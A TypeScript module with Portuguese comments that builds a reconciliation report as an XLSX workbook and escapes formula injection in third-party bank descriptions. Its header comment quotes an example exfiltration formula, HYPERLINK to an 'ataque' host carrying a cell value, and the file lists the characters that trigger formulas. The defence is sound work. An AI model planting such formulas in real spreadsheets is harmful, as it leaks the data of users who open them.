/**
 * Export do relatorio em XLSX, com uma aba por tipo de divergencia.
 *
 * Cuidado central deste arquivo: **formula injection**.
 *
 * O extrato traz descricao escrita por terceiros. Uma linha com descricao
 * `=HYPERLINK("http://ataque/"&A1,"clique")` vira formula ATIVA quando o
 * contador abrir a planilha - o Excel executa o que estiver na celula, nao o
 * que o sistema quis dizer. Por isso todo texto que comeca com `= + - @` (ou
 * tab/CR, que o Excel tambem trata como inicio de formula) recebe apostrofo na
 * frente: a celula passa a ser texto literal.
 *
 * Dinheiro sai como NUMERO, nao texto, para o usuario poder somar na planilha -
 * e o motivo de existir um export em XLSX em vez de PDF apenas. O calculo do
 * sistema continua sendo feito em centavos inteiros; o float so aparece na
 * apresentacao, do lado do Excel.
 */
import ExcelJS from "exceljs";

import type { LinhaRelatorio, Relatorio } from "../conciliacao/servico.js";

/** Caracteres que fazem o Excel interpretar a celula como formula. */
const GATILHOS_DE_FORMULA = ["=", "+", "-", "@", "\t", "\r"];

const FORMATO_MOEDA = '#,##0.00;[Red]-#,##0.00';

/** Neutraliza texto que o Excel executaria. */
export function escaparParaPlanilha(texto: string): string {
  if (texto === "") return texto;

  return GATILHOS_DE_FORMULA.some((gatilho) => texto.startsWith(gatilho)) ? `'${texto}` : texto;
}

function ajustarLarguras(planilha: ExcelJS.Worksheet, larguras: number[]): void {
  larguras.forEach((largura, indice) => {
    const coluna = planilha.getColumn(indice + 1);
    coluna.width = largura;
  });

  planilha.getRow(1).font = { bold: true };
}

function abaDeLancamentos(
  pasta: ExcelJS.Workbook,
  titulo: string,
  linhas: LinhaRelatorio[],
): void {
  const planilha = pasta.addWorksheet(titulo);

  planilha.addRow(["Data", "Valor", "Descricao", "Linha no arquivo"]);

  for (const linha of linhas) {
    const adicionada = planilha.addRow([
      linha.data,
      Number(linha.valor),
      escaparParaPlanilha(linha.descricao),
      linha.linhaOrigem ?? "",
    ]);

    adicionada.getCell(2).numFmt = FORMATO_MOEDA;
  }

  ajustarLarguras(planilha, [12, 14, 60, 16]);
}

export async function gerarXlsx(relatorio: Relatorio): Promise<Buffer> {
  const pasta = new ExcelJS.Workbook();
  pasta.creator = "Conciliador";
  pasta.created = new Date();

  const resumo = pasta.addWorksheet("Resumo");
  resumo.addRow(["Campo", "Valor"]);

  const itensResumo: Array<[string, string | number]> = [
    ["Conciliacao", escaparParaPlanilha(relatorio.nome)],
    ["Status", relatorio.status],
    ["Criada em", relatorio.criadoEm.slice(0, 19).replace("T", " ")],
    ["Processada em", relatorio.processadoEm?.slice(0, 19).replace("T", " ") ?? "-"],
    ["Tolerancia de dias", relatorio.parametros.toleranciaDias],
    ["Tolerancia de valor", Number(relatorio.parametros.toleranciaValor)],
    ["Score minimo (fuzzy)", relatorio.parametros.scoreMinimoFuzzy],
    ["Lancamentos do banco", relatorio.totais.lancamentosBanco],
    ["Lancamentos do controle", relatorio.totais.lancamentosControle],
    ["Conciliados", relatorio.totais.conciliados],
    ["  exatos", relatorio.porTipo.EXATO],
    ["  por tolerancia", relatorio.porTipo.TOLERANCIA],
    ["  por similaridade", relatorio.porTipo.FUZZY],
    ["  parcelados", relatorio.porTipo.PARCELADO],
    ["So no banco", relatorio.totais.somenteBanco],
    ["So no controle", relatorio.totais.somenteControle],
    ["Duplicados", relatorio.totais.duplicados],
    ["Valor so no banco", Number(relatorio.totais.valorSomenteBanco)],
    ["Valor so no controle", Number(relatorio.totais.valorSomenteControle)],
    ["Diferenca liquida", Number(relatorio.totais.diferencaLiquida)],
  ];

  for (const [campo, valor] of itensResumo) {
    const linha = resumo.addRow([campo, valor]);
    if (typeof valor === "number" && campo.toLowerCase().includes("valor")) {
      linha.getCell(2).numFmt = FORMATO_MOEDA;
    }
  }

  ajustarLarguras(resumo, [28, 22]);

  const conciliados = pasta.addWorksheet("Conciliados");
  conciliados.addRow([
    "Tipo",
    "Score",
    "Dif. dias",
    "Dif. valor",
    "Data banco",
    "Valor banco",
    "Descricao banco",
    "Data controle",
    "Valor controle",
    "Descricao controle",
  ]);

  for (const match of relatorio.conciliados) {
    // Parcelado tem N linhas do controle para 1 do banco: a linha do banco
    // aparece so na primeira, para nao parecer que o debito foi cobrado varias
    // vezes.
    const maiorLado = Math.max(match.banco.length, match.controle.length);

    for (let i = 0; i < maiorLado; i += 1) {
      const banco = match.banco[i];
      const controle = match.controle[i];

      const linha = conciliados.addRow([
        i === 0 ? match.tipo : "",
        i === 0 ? match.score : "",
        i === 0 ? match.difDias : "",
        i === 0 ? Number(match.difValor) : "",
        banco?.data ?? "",
        banco === undefined ? "" : Number(banco.valor),
        escaparParaPlanilha(banco?.descricao ?? ""),
        controle?.data ?? "",
        controle === undefined ? "" : Number(controle.valor),
        escaparParaPlanilha(controle?.descricao ?? ""),
      ]);

      linha.getCell(4).numFmt = FORMATO_MOEDA;
      linha.getCell(6).numFmt = FORMATO_MOEDA;
      linha.getCell(9).numFmt = FORMATO_MOEDA;
    }
  }

  ajustarLarguras(conciliados, [14, 8, 10, 12, 12, 14, 40, 14, 14, 40]);

  abaDeLancamentos(pasta, "So no banco", relatorio.somenteBanco);
  abaDeLancamentos(pasta, "So no controle", relatorio.somenteControle);
  abaDeLancamentos(pasta, "Duplicados", relatorio.duplicados);

  const buffer = await pasta.xlsx.writeBuffer();

  return Buffer.from(buffer);
}
